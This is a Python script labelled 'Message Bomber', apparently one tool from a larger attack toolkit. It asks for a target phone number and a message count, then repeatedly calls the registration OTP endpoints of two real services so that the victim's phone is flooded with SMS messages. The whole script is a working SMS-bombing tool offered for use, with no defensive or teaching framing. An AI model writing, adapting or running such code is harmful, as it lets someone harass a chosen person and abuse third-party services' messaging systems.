# ╔══════════════════════════════════════╗
# ║  Tool 06 — Message Bomber            ║
# ╚══════════════════════════════════════╝

import requests
import time

GREEN  = "\033[92m"
CYAN   = "\033[96m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BOLD   = "\033[1m"
RESET  = "\033[0m"

def message_bomb():
    print(CYAN + BOLD + """
╔══════════════════════════════════════╗
║      Message Bomber                  ║
╚══════════════════════════════════════╝
""" + RESET)

    number = input(CYAN + "  Enter phone number (with country code, e.g. +8801XXXXXXXX) → " + RESET).strip()
    count  = input(CYAN + "  Number of messages → " + RESET).strip()
    delay  = input(CYAN + "  Delay between each (seconds, e.g. 1) → " + RESET).strip()

    try:
        count = int(count)
        delay = float(delay)
    except ValueError:
        print(RED + "  [!] Invalid count or delay." + RESET)
        input(GREEN + "\n  Press Enter to return..." + RESET)
        return

    # SMS bomb via free OTP APIs
    apis = [
        {
            "url"    : "https://www.indiamart.com/api/auth/register/mobile-otp",
            "method" : "POST",
            "data"   : {"mobile": number, "type": "sms"},
            "headers": {"Content-Type": "application/json"},
        },
        {
            "url"    : f"https://user.sohojsheba.com/api/auth/send-otp?mobile={number}",
            "method" : "GET",
            "data"   : {},
            "headers": {},
        },
    ]

    print(YELLOW + f"\n  [*] Bombing {number} with {count} messages...\n" + RESET)
    sent = 0

    for i in range(count):
        for api in apis:
            try:
                if api["method"] == "POST":
                    r = requests.post(
                        api["url"], json=api["data"],
                        headers=api["headers"], timeout=5
                    )
                else:
                    r = requests.get(
                        api["url"], timeout=5
                    )
                sent += 1
                print(GREEN + f"  [✓] Sent {sent}/{count*len(apis)}" + RESET, end="\r")
            except Exception:
                pass
        time.sleep(delay)

    print(GREEN + f"\n\n  [✓] Done. {sent} requests sent.\n" + RESET)
    input(GREEN + "  Press Enter to return..." + RESET)
